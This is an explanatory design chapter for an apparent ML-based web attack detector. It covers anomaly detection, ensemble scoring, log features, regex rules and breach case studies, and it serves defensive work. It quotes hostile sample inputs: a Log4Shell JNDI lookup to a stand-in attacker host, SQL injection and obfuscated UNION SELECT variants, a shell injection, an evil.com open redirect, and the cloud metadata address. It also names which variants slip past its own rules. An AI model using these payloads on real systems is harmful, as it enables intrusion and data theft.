# Core Security Concepts

This document covers the security and machine learning concepts behind AngelusVigil. These aren't textbook definitions. We'll dig into how each concept is actually implemented in the codebase and why the design choices matter.

## Anomaly Detection

### What It Is

Anomaly detection identifies data points that don't fit the expected pattern. In the context of web traffic, "expected" means the normal behavior of legitimate users and applications. Anything that deviates significantly from that baseline is flagged as potentially malicious.

This is fundamentally different from signature-based detection (like traditional WAFs), which compares requests against a database of known attack patterns. Signature detection can only catch attacks it already knows about. Anomaly detection can catch attacks it has never seen before, as long as they look different from normal traffic.

### Why It Matters

In December 2021, the Log4Shell vulnerability (CVE-2021-44228) was disclosed. Nine minutes later, a request with a `${jndi:ldap://...}` payload arrived at Cloudflare, and from the next day on, Cloudflare blocked [thousands of them per minute](https://blog.cloudflare.com/exploitation-of-cve-2021-44228-before-public-disclosure-and-evolution-of-waf-evasion-patterns/). Its [first WAF rule](https://blog.cloudflare.com/how-cloudflare-security-responded-to-log4j2-vulnerability/) came after almost 20 hours, and attackers soon disguised the payload to get past simple rules. An anomaly detector doesn't need to know the exploit. It can flag a request like this the first time it sees one, as long as its features measure what is unusual about it.

The 2020 SolarWinds attack (SUNBURST) is another example. The attackers used legitimate-looking HTTP requests to blend in with normal Orion platform traffic. But the requests went to servers that had nothing to do with SolarWinds ([Mandiant](https://cloud.google.com/blog/topics/threat-intelligence/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor)). A detector that has learned which hosts a server normally contacts could have raised an early warning.

### How It Works

AngelusVigil uses an **autoencoder** for anomaly detection. The concept is simple: train a neural network to compress and reconstruct normal traffic. If a new request can't be reconstructed well (high reconstruction error), it's probably abnormal.

```
Input (35 features) ──► Encoder ──► Bottleneck (6 dims) ──► Decoder ──► Reconstruction (35 features)
                                                                              │
                                                                   Compare with input
                                                                              │
                                                                   MSE = anomaly score
```

The autoencoder architecture in this project:

```
35 ──► 24 ──► 12 ──► 6 ──► 12 ──► 24 ──► 35
 input              bottleneck              output
```

The bottleneck forces the network to learn a compressed representation of normal traffic. Attack requests contain patterns the autoencoder never saw during training, so they reconstruct poorly. The reconstruction error (mean squared error between input and output) becomes the anomaly score.

During training, only normal (benign) traffic is used. The model learns to compress and reconstruct legitimate requests. During inference, the reconstruction error is compared against a calibrated threshold (set at the 99.5th percentile of validation set errors). An error at the threshold becomes an anomaly score of 0.5, and twice the threshold or more becomes 1.0.

### Normal Has to Include the Context

A model only knows the normal it was shown. A live request never comes alone: it has a client that did something in the last ten minutes, a weekday, an hour, a country. A generated request, or one from a public dataset, has none of that. Train on it as it is, and every windowed feature is 0 in every training row. The first real request, with a request count of 1, then looks like nothing the model has ever seen, and so does everything after it.

`as_sessions` in `ml/sessions.py` fixes this by turning bare requests into the traffic of clients, each with an address, a user agent, a pace, and a start within the last 28 days. `vectorize` then replays them through the extractor, window code, and encoder that live requests go through. Attacks and normal requests get their clients from the same function. If attacks came from faster clients or got more 404s, the random forest would learn that instead of the attack.

Scale matters as well. The reconstruction error is a mean over 35 features, and a response of 9,400,000 bytes would drown the other 34. `FeatureScaler` in `ml/scaler.py` takes the logarithm of counts, lengths, sizes, and durations, then subtracts the mean of every feature and divides by its standard deviation.

### What Anomaly Detection Sees Here

1. **Application-layer DDoS** - Requests that are individually valid but collectively abnormal. The autoencoder gives an ordinary request about 0.2. For a client that sends 1,200 requests in a minute, the per-IP windowed features drive the score to between 0.75 and 1.0. No two trainings end with the same model, so the exact number differs.

2. **Credential stuffing** - Repeated POST requests to a login endpoint. `req_count_1m` and `error_rate_5m` build a behavioral profile that stands out even though each request looks normal. 600 failed logins in a minute score as high as the flood.

3. **Zero-day exploits** - Only as far as the features reach. Little of a payload arrives in the 35 numbers: how long the query is, how many parameters it has, whether it is encoded, and `has_attack_pattern`, which is set by a rule. No feature measures the characters of the query string. With the rules switched off, a Log4Shell string scores like an ordinary search, and it's the rule engine that catches it.

### Limitations

Anomaly detection produces false positives. A legitimate user doing something unusual (bulk API calls, automated testing) looks anomalous too. That's why AngelusVigil uses an ensemble approach rather than relying on the autoencoder alone. With the default weights, no single model can raise an alert by itself: an autoencoder score of 1.0 is worth 0.28 of the final score, and the lowest alert is at 0.50. The flood and the failed logins above raise an alert because a behavioral rule matches them as well.

It also can't tell you *what* an attack is. The autoencoder says "this is weird" but doesn't say "this is SQL injection." That's what the rule engine and random forest classifier add.

## Ensemble Learning

### What It Is

Ensemble learning combines predictions from multiple models to make a final decision. The idea is that different models have different strengths and weaknesses. Combining them produces better results than any single model alone.

AngelusVigil uses three models with weighted voting:

```
                   ┌──────────────────┐
                   │ Autoencoder (AE) │  Weight: 0.40
                   │ Unsupervised     │  "How weird is this request?"
                   └────────┬─────────┘
                            │
┌──────────┐    ┌───────────┴───────────┐    ┌──────────────┐
│  Feature  │───►│  Ensemble Fusion      │───►│ Final Score  │
│  Vector   │    │  Weighted Average     │    │  [0.0, 1.0]  │
└──────────┘    └───────────┬───────────┘    └──────────────┘
                            │
                   ┌────────┴─────────┐
                   │ Random Forest    │  Weight: 0.40
                   │ Supervised       │  "Is this an attack?"
                   └────────┬─────────┘
                            │
                   ┌────────┴─────────┐
                   │ Isolation Forest │  Weight: 0.20
                   │ Unsupervised     │  "Is this an outlier?"
                   └──────────────────┘
```

### Why Three Models?

Each model brings a different perspective:

**Autoencoder (40% weight)** - Trained only on normal traffic. Good at catching anything that looks "off" compared to the baseline. High recall (catches most attacks) but can be noisy (flags unusual but benign requests too). The reconstruction error approach means it doesn't need labeled attack data to learn.

**Random Forest (40% weight)** - Trained on labeled data (both normal and attack samples). Good at classifying known attack types with high precision. Uses SMOTE oversampling to handle the class imbalance problem (attacks are rare compared to normal traffic). Can't catch attack types it wasn't trained on.

**Isolation Forest (20% weight)** - Another unsupervised approach that isolates anomalies by random partitioning. Anomalies require fewer splits to isolate because they sit in sparse regions of the feature space. Gets the lowest weight because it has a blind spot.

That blind spot is worth understanding. A tree can only split on a feature that varies in its training data. `has_attack_pattern`, `has_double_encoding`, and `is_known_scanner` are 0 in all ordinary traffic, so no tree of the forest ever looks at them, and those are the features that give away every generated attack. Compare the cards on the Models page: alone, the forest finds only about a quarter of these attacks. The autoencoder was trained on the same requests and finds them all, because a feature that was always 0 and is suddenly 1 makes a large reconstruction error. What the forest does see is unusual combinations of the features that do vary, such as request rates, path lengths, and response sizes.

### Why It Matters

In 2013, attackers planted card-stealing malware in Target's network. According to Bloomberg Businessweek, Target's detection system noticed it and alerted the security team, which had time to stop the theft and did not act. About 40 million card numbers were stolen. An alert is only worth something if the people who read it believe it, and they stop believing a detector that is often wrong. A single model has to choose between missing attacks and raising false alarms. An ensemble raises an alert when several independent views agree, so it can be strict without crying wolf.

### How Scores Are Combined

The ensemble fusion happens in two stages. First, raw model scores are normalized to [0, 1]:

```python
def normalize_ae_score(error: float, threshold: float) -> float:
    if threshold <= 0:
        return 0.0
    return min(error / (threshold * 2), 1.0)

def normalize_if_score(raw_score: float) -> float:
    return (1 - raw_score) / 2.0
```

The autoencoder score is normalized against 2x the calibrated threshold. The isolation forest score is inverted (sklearn returns negative values for anomalies, positive for normal) and scaled.

Then the normalized scores are fused with weighted averaging:

```python
def fuse_scores(scores: dict[str, float], weights: dict[str, float]) -> float:
    total = 0.0
    weight_sum = 0.0
    for key, weight in weights.items():
        if key in scores:
            total += scores[key] * weight
            weight_sum += weight
    if weight_sum == 0:
        return 0.0
    return total / weight_sum
```

The fusion function gracefully handles missing models. If only the autoencoder and random forest are loaded, the isolation forest weight is excluded and the remaining weights are renormalized. That makes it easy to try an ensemble without one of them. The backend itself loads all three models or none, and a retrain replaces them together.

Finally, the ML ensemble score is blended with the rule engine score:

```python
def blend_scores(ml_score: float, rule_score: float, ml_weight: float = 0.7) -> float:
    return min(ml_score * ml_weight + rule_score * (1.0 - ml_weight), 1.0)
```

ML gets 70% influence, rules get 30%. On its own, that blend would let calm models talk down a certain match: a Log4Shell payload with a rule score of 0.95 and an ML score of 0.10 blends to 0.355, which is LOW. So `Pipeline._score_request` uses the rule score as a floor:

```python
fused = fuse_scores(per_model, self._ensemble_weights)
final_score = max(final_score, blend_scores(fused, final_score))
```

`final_score` starts out as the rule score. The models can raise the score of a match, and they can raise an alert for a request that no rule matches if they agree, but they can't hide a match.

### Severity Classification

The final score maps to three severity tiers:

| Score Range | Severity | Action |
|---|---|---|
| 0.70 - 1.00 | HIGH | Log + store + publish to the dashboard |
| 0.50 - 0.69 | MEDIUM | Log + store + publish to the dashboard |
| 0.00 - 0.49 | LOW | Log only |

## Feature Engineering for HTTP Traffic

### What It Is

Feature engineering transforms raw data (nginx log lines) into numeric vectors that ML models can process. The quality of your features determines the ceiling of your model's performance. You can always improve a model's architecture, but you can't overcome bad features.

### Why It Matters

A raw nginx log line looks like this:

```
192.168.1.100 - - [15/Mar/2026:14:22:31 +0000] "GET /api/users?id=1' OR '1'='1 HTTP/1.1" 200 1234 "-" "sqlmap/1.5"
```

A human can immediately spot the SQL injection payload and the sqlmap user agent. But an ML model needs numbers. Feature engineering is the bridge between "text a human can read" and "numbers a model can learn from."

### The 35-Dimensional Feature Vector

AngelusVigil extracts two types of features that are concatenated into a single 35-dimensional vector:

**23 Per-Request Features** (stateless, computed from a single log entry):

| Feature | Type | What It Captures |
|---|---|---|
| `http_method` | categorical | GET, POST, PUT, DELETE, etc. |
| `path_depth` | numeric | Number of `/` segments (deeper paths are unusual) |
| `path_entropy` | numeric | Shannon entropy of the path string (attack payloads have high entropy) |
| `path_length` | numeric | Raw character count |
| `query_string_length` | numeric | Long query strings often carry injection payloads |
| `query_param_count` | numeric | Number of `&`-separated parameters |
| `has_encoded_chars` | boolean | URL-encoded characters like `%27` (single quote) |
| `has_double_encoding` | boolean | Double-encoded chars like `%2527` (evasion technique) |
| `status_code` | numeric | HTTP response code |
| `status_class` | categorical | 2xx, 3xx, 4xx, 5xx grouping |
| `response_size` | numeric | Body size in bytes |
| `hour_of_day` | numeric | 0-23, captures time-of-day patterns |
| `day_of_week` | numeric | 0-6, captures weekly patterns |
| `is_weekend` | boolean | Weekend vs weekday |
| `ua_length` | numeric | User-Agent string length |
| `ua_entropy` | numeric | Shannon entropy of the UA string |
| `is_known_bot` | boolean | Matches known bot signatures (Googlebot, etc.) |
| `is_known_scanner` | boolean | Names a scanner as a whole word (sqlmap, nikto, etc.), so `ZAP/2.14.0` counts and `Zapier` does not |
| `has_attack_pattern` | boolean | At least one attack pattern rule matches |
| `special_char_ratio` | numeric | Ratio of non-alphanumeric characters in the path |
| `file_extension` | categorical | `.php`, `.asp`, `.env`, etc. |
| `country_code` | categorical | GeoIP country code |
| `is_private_ip` | boolean | RFC 1918 private address |

**12 Per-IP Windowed Features** (stateful, computed from Redis sorted sets):

| Feature | Window | What It Captures |
|---|---|---|
| `req_count_1m` | 1 min | Immediate request rate (burst detection) |
| `req_count_5m` | 5 min | Short-term sustained rate |
| `req_count_10m` | 10 min | Medium-term pattern |
| `error_rate_5m` | 5 min | Ratio of 4xx/5xx responses (scanners trigger lots of errors) |
| `unique_paths_5m` | 5 min | Path diversity (scanners enumerate many paths) |
| `unique_uas_10m` | 10 min | User-Agent diversity (rotating UAs is a bot fingerprint) |
| `method_entropy_5m` | 5 min | Shannon entropy of HTTP methods used |
| `avg_response_size_5m` | 5 min | Mean response body size |
| `status_diversity_5m` | 5 min | Count of distinct status codes |
| `path_depth_variance_5m` | 5 min | Variance in path depth |
| `inter_request_time_mean` | 10 min | Average time between requests in ms |
| `inter_request_time_std` | 10 min | Standard deviation of request intervals |

The counts cover every request in the window. Ratios, averages, variances, and intervals are computed from the client's latest 500 requests in it, so that a client with 30,000 requests in the window costs no more to judge than one with 500.

### Shannon Entropy

Shannon entropy measures the randomness of a string. The formula:

```
H(s) = -Σ (count(c) / len(s)) * log2(count(c) / len(s))
```

Normal paths like `/api/v1/users` have low entropy because characters repeat and follow predictable patterns. Attack payloads like `/api/search?q=%27%20UNION%20SELECT%20*%20FROM%20users--` have high entropy because they contain a wide variety of characters.

The implementation in the codebase:

```python
def _shannon_entropy(s: str) -> float:
    if not s:
        return 0.0
    length = len(s)
    counts = Counter(s)
    return -sum((c / length) * math.log2(c / length) for c in counts.values())
```

This is applied to the request path, without the query string, and to the User-Agent string. Legitimate User-Agents like `Mozilla/5.0 (Windows NT 10.0; Win64; x64)` have predictable entropy ranges. Scanner tools like `sqlmap/1.5.2#stable` or randomized UAs used by botnets tend to fall outside those ranges.

### Why Windowed Features Need Redis

Per-request features are stateless. You can compute them from a single log line. But behavioral detection requires context: "Is this IP sending requests faster than usual? Has it hit an unusual number of distinct paths?"

AngelusVigil stores per-IP request history in Redis sorted sets, with the Unix timestamp as the score. This makes windowed queries efficient:

```
ZADD ip:192.168.1.100:requests <timestamp> <request_id>
ZCOUNT ip:192.168.1.100:requests <5m_ago> +inf
```

The `ZCOUNT` operation returns how many requests from this IP fell within the last 5 minutes, computed in O(log N) time. Seven sorted sets per IP track different dimensions (requests, paths, statuses, user agents, sizes, methods, depths), and all writes + reads happen in a single pipelined round-trip to minimize latency.

Keys auto-expire after 15 minutes (`KEY_TTL = 900`), so Redis memory usage stays bounded even under heavy traffic.

## Rule-Based Detection (Cold-Start)

### What It Is

Rule-based detection uses handcrafted patterns to identify known attack types. AngelusVigil's rule engine is inspired by the ModSecurity Core Rule Set (CRS), the open source WAF ruleset published by OWASP.

### Why It Matters

ML models need training data. On day one, you have no data and no models. The rule engine provides immediate protection with zero training, covering the most common web attack categories.

Even after ML models are trained, rules remain valuable. They catch well-known attacks with high confidence and provide explainability ("this request matched the SQL injection pattern") that ML scores alone can't.

### Attack Pattern Rules

The rule engine evaluates 10 regex-based patterns against each request:

| Rule | Score | What It Catches |
|---|---|---|
| LOG4SHELL | 0.95 | `${jndi:ldap://...}` and variations (CVE-2021-44228) |
| COMMAND_INJECTION | 0.90 | A shell command after `;`, a pipe, `&&`, or a line break, or inside `$()` and backticks |
| SQL_INJECTION | 0.85 | `UNION SELECT`, `' OR 1=1`, comments that cut off a statement, `SLEEP(5)` |
| XXE_INJECTION | 0.82 | `<!ENTITY`, `<!DOCTYPE`, `xmlns:xi=` |
| XSS | 0.80 | `<script>`, `javascript:`, event handlers (`onerror=`) |
| FILE_INCLUSION | 0.75 | `php://filter`, `data://`, `expect://` wrappers |
| SSRF | 0.70 | Cloud metadata endpoints (`169.254.169.254`), parameters holding an internal URL |
| CRLF_INJECTION | 0.65 | A line break followed by a response header such as `Set-Cookie:` |
| PATH_TRAVERSAL | 0.60 | `../`, sensitive files such as `/etc/passwd` and `/.env` |
| OPEN_REDIRECT | 0.55 | `next=//evil.com`, an unencoded URL in a redirect parameter |

### Matching What the Client Sent

nginx logs the request line the way it arrived, so it's percent-encoded, and it writes quotes and backslashes as `\x22` and `\x5C`. A log line that says `q=%3Cscript%3E` doesn't contain `<script>`, and a pattern run on it finds nothing.

`matching_rules` in `core/features/matcher.py` therefore undoes nginx's escaping, then tries every pattern on the URI as sent and on up to two URL-decoded versions of it. The second round catches `%253Cscript%253E`, which some applications decode twice. Two rules differ:

- OPEN_REDIRECT only sees the URI as sent. A properly encoded `redirect_uri=https%3A%2F%2Fapp.example.com` is part of every OAuth login
- LOG4SHELL also inspects the User-Agent and the Referer, because Log4j evaluates a lookup in anything the application logs

The rule engine and the `has_attack_pattern` feature both call `matching_rules`, so the models learn from the same definition of an attack that the rules score.

### Behavioral Rules

Three rules judge the client rather than the request:

| Rule | Fires When | Score |
|---|---|---|
| SCANNER_UA | The User-Agent names a security scanner | 0.50 |
| RATE_ANOMALY | The client sent more than 300 requests in the last minute | 0.50 |
| HIGH_ERROR_RATE | More than 50% of at least 20 requests in 5 minutes were answered with 4xx or 5xx | 0.50 |

0.50 is the lowest MEDIUM score, so each of them raises an alert on its own. The limits leave room for ordinary visitors: opening a few pages made of many files takes over 200 requests in a minute, and a visitor whose first request is a 404 has an error rate of 100%.

Once such a rule matches, it matches for every further request of that client. Storing each of them would bury the dashboard, and behind a proxy, where all visitors share one address, it would do so with normal traffic. `AlertDispatcher` lets one alert through per client, rule, and severity in each 10-minute window. Requests with a payload are never held back.

### Scoring Logic

When multiple rules match, the final score isn't just the maximum. It's the highest individual score plus a 0.05 boost per additional matching rule, capped at 1.0:

```python
scores = sorted([s for _, s in matched], reverse=True)
threat_score = min(
    scores[0] + _BOOST_PER_ADDITIONAL_RULE * (len(scores) - 1),
    1.0,
)
```

This means a request matching both SQL injection (0.85) and double-encoding (0.40) scores 0.90, not 0.85. The boost captures the intuition that multi-technique attacks are more suspicious than single-pattern matches.

### Common Pitfalls

**Mistake: Relying solely on regex patterns for SQL injection detection**

```
# This regex catches basic injection
r"UNION\s+SELECT"

# But misses obfuscated variants
# UNI/**/ON SEL/**/ECT
# 0x554e494f4e2053454c454354 (hex-encoded)
```

Decoding the request closes the largest gap, but both of these variants still get through AngelusVigil. The models don't help either, because no feature shows them what is odd about the query string. Catching such a variant takes another normalization step, such as removing inline comments before matching, or a feature that measures it.

**Mistake: Matching keywords without their context**

`order by`, `select`, an apostrophe, and `--` all appear in what people type into a search box. "O'Brien & Sons" and "how to create table in word" are not attacks. A pattern has to ask for the part that only an injection needs: a comparison after the quote, a comment that cuts off the rest of the statement, a function call with a number in it. Shell commands have the same problem. `;cat flag.txt` reads a file and "cats; cat food" is a search, so COMMAND_INJECTION asks for an option, a path, or a file name behind most commands. The price is that `;cat flag` gets through. `tests/test_rule_coverage.py` holds a list of ordinary URLs and searches that must match no rule. Add to it whenever you add a pattern.

**Mistake: Letting a pattern repeat without a bound**

```
# Every <svg starts a scan to the end of the text, and .*? and \w+ overlap
r"<\s*svg\b.*?on\w+\s*="
```

The rules run on text that an attacker writes, in the same event loop that serves the API and the health check. This pattern needs 0.06 seconds for 1 KB of repeated `<svg/` and `on`, and eight times as long each time the text doubles. At 8 KB, the longest request line nginx accepts by default, that is half a minute during which nothing else happens. The patterns in `patterns.py` bound every repetition that can start in many places, and `matcher.py` reduces runs of whitespace to one character so that no pattern has to repeat `\s`.

**Mistake: Setting rule scores too high**

Giving every rule a score of 0.90+ makes the severity system useless. AngelusVigil calibrates scores so that only the most dangerous patterns (Log4Shell, command injection) score 0.90 or more. Lower-confidence matches like open redirect (0.55) appropriately reflect that these patterns have higher false positive rates.

## How These Concepts Relate

```
Raw Log Line
    │
    ▼
Feature Engineering (35-dim vector)
    │
    ├──────────────────────┐
    ▼                      ▼
Rule Engine            ML Ensemble
(pattern + threshold)  (AE + RF + IF)
    │                      │
    └──────┬───────────────┘
           ▼
    Score Blending
    max(rules, 0.3 rules + 0.7 ML)
           │
           ▼
    Severity Classification
    (HIGH / MEDIUM / LOW)
           │
           ▼
    Alert Dispatch
    (store + WebSocket + log)
```

Feature engineering feeds both detection paths. The rule engine uses the raw features (path, query string, user agent) and windowed aggregates (request rate, error rate). The ML ensemble uses the encoded 35-dimensional float vector. Both paths produce scores in [0, 1] that get blended for the final decision.

Retraining closes the cycle: stored attacks and a sample of ordinary requests become training data for the next round of models. An event that carries a review label is used the way the label says. Building the endpoint that sets it is Challenge 4 in [04-CHALLENGES.md](./04-CHALLENGES.md).

## Industry Standards and Frameworks

### OWASP Top 10

This project detects attacks from several categories of the OWASP Top 10 (2021), above all these four:

- **A03:2021 Injection** - SQL injection, command injection, and cross-site scripting patterns are directly matched by the rule engine and captured by the ML models through feature engineering (high entropy, encoded characters, attack pattern flags)
- **A07:2021 Identification and Authentication Failures** - Credential stuffing detection via windowed request rates and error rates against login endpoints
- **A10:2021 Server-Side Request Forgery (SSRF)** - Rule engine matches internal IP ranges and cloud metadata endpoints like `169.254.169.254`
- **A01:2021 Broken Access Control** - Path traversal detection via both rules (`../` patterns) and features (unusual path depth, high special character ratio)

### MITRE ATT&CK

Relevant techniques this project detects or monitors:

- **T1190 - Exploit Public-Facing Application** - The primary threat model. All rule patterns and ML detection target exploitation of web-facing services
- **T1595 - Active Scanning** - Scanner detection via User-Agent signatures (nikto, sqlmap, nmap) and behavioral fingerprints (high unique path count, uniform request intervals)
- **T1110 - Brute Force** - Rate anomaly detection and error rate monitoring catch credential brute-force attempts
- **T1071.001 - Application Layer Protocol: Web Protocols** - The entire system monitors HTTP traffic patterns for anomalous communication

### CWE

Common weakness enumerations the rule engine targets:

- **CWE-89** - SQL Injection
- **CWE-79** - Cross-site Scripting (XSS)
- **CWE-78** - OS Command Injection
- **CWE-22** - Path Traversal
- **CWE-918** - Server-Side Request Forgery (SSRF)
- **CWE-113** - HTTP Response Splitting (CRLF Injection)
- **CWE-601** - Open Redirect
- **CWE-917** - Expression Language Injection (Log4Shell)

## Real World Examples

### Case Study 1: The Log4Shell Pandemic (2021)

On December 9, 2021, a critical vulnerability in Apache Log4j was publicly disclosed (CVE-2021-44228). The vulnerability allowed remote code execution via JNDI lookups embedded in log messages. Attackers could trigger it by injecting `${jndi:ldap://attacker.com/exploit}` into any field that got logged, including HTTP headers, path parameters, and User-Agent strings.

Within 72 hours, mass scanning was detected across the internet. On December 12, Cloudflare blocked [about 27,000 Log4Shell requests per minute](https://blog.cloudflare.com/exploitation-of-cve-2021-44228-before-public-disclosure-and-evolution-of-waf-evasion-patterns/) on average. WAF vendors pushed rules, but organizations running unpatched software without WAFs were wide open.

What AngelusVigil makes of such an attack:
- The rule engine has a dedicated LOG4SHELL pattern (score 0.95) matching `${jndi:` and common evasion variants like `${${lower:j}ndi:}` in the URI, the User-Agent, and the Referer, percent-encoded or not
- The behavioral rules report the mass scanning itself: more than 300 requests in a minute, or mostly errors, from one address
- The models raise the score of the match, but they would not have found the payload before the rule existed. No feature measures the characters of a query string. Adding one is a good exercise in what anomaly detection depends on

### Case Study 2: Capital One Breach (2019)

In 2019, a former AWS employee exploited a misconfigured WAF on Capital One's AWS infrastructure to perform SSRF attacks against the EC2 metadata service at `169.254.169.254`. She retrieved IAM credentials and used them to exfiltrate data from S3 buckets containing 100 million credit applications.

The attack involved HTTP requests to internal IP addresses through the public-facing web application. AngelusVigil's rule engine specifically matches requests that name `169.254.169.254` or pass an internal URL in a parameter (SSRF rule, score 0.70).

### Case Study 3: Equifax Breach via Apache Struts (2017)

The Equifax breach exposed 147 million records through CVE-2017-5638, a remote code execution vulnerability in Apache Struts. Attackers exploited it for months before detection. The exploits seen in March 2017 carried their payload in the `Content-Type` HTTP header, where a rule that only looks at the path does not see it. Equifax had installed an intrusion detection rule for the vulnerability two months before the attack, but an expired certificate kept the system from reading the encrypted traffic ([House Oversight Committee](https://oversight.house.gov/wp-content/uploads/2018/12/Equifax-Report.pdf)).

AngelusVigil only sees what nginx writes to the access log: the request line, the status, the response size, the Referer, and the User-Agent. The `Content-Type` header is not in there, so this payload would have been invisible. What the log does show is the activity after the break-in: unusual paths, atypical response sizes from data exfiltration, and the request patterns of the attacker's tools.

## Testing Your Understanding

Before moving to the architecture, make sure you can answer:

1. Why does the autoencoder train only on normal traffic rather than on a mix of normal and attack samples? What advantage does this give for detecting novel attacks?

2. If you had to choose between the random forest (supervised) and the isolation forest (unsupervised) for a deployment where you have no labeled attack data at all, which would you pick and why? What would you lose?

3. The rule engine gives SQL injection a score of 0.85 and path traversal a score of 0.60. Why the difference? Think about false positive rates and attacker intent.

4. Why are the windowed features (computed from Redis) important for detecting attacks that per-request features miss? Give a specific example.

5. The ensemble weights are 40/40/20 (AE/RF/IF). What would happen if you set the autoencoder weight to 90% and dropped the others to 5% each?

If these questions feel unclear, re-read the relevant sections. The architecture and implementation docs will make more sense once these fundamentals click.

## Further Reading

**Essential:**
- [OWASP ModSecurity Core Rule Set](https://coreruleset.org/) - The open source WAF ruleset that inspired AngelusVigil's rule engine. Understanding CRS rules helps you write better detection patterns
- [MITRE ATT&CK for Enterprise](https://attack.mitre.org/matrices/enterprise/) - The framework for mapping attack techniques. Essential for understanding what your detection system should catch
- [Scikit-learn Isolation Forest documentation](https://scikit-learn.org/stable/modules/outlier_detection.html) - Clear explanation of how isolation forests work, with mathematical details on the scoring function

**Deep dives:**
- Liu, Ting, and Zhou, "Isolation Forest" (2008) - The original paper introducing isolation forests. Explains why anomalies are easier to isolate than normal points and the theoretical basis for the scoring function
- [Google's Rules of Machine Learning](https://developers.google.com/machine-learning/guides/rules-of-ml) - Practical lessons on when ML helps and when it doesn't. Rule #1 is "Don't be afraid to launch a product without machine learning," which is exactly why AngelusVigil starts with rules
- Chandola, Banerjee, and Kumar, "Anomaly Detection: A Survey" (2009) - Comprehensive survey of anomaly detection techniques. Useful for understanding where autoencoders fit in the broader landscape

**Historical context:**
- [Apache Log4j Security Vulnerabilities](https://logging.apache.org/log4j/2.x/security.html) - The official advisory for Log4Shell. Reading the actual CVE and affected versions gives you context for the detection rule
- Krebs on Security, ["What We Can Learn from the Capital One Hack"](https://krebsonsecurity.com/2019/08/what-we-can-learn-from-the-capital-one-hack/) (2019) - How the misconfigured WAF was tricked into asking the metadata service for credentials. Understanding the attack chain helps you see why metadata endpoint detection matters
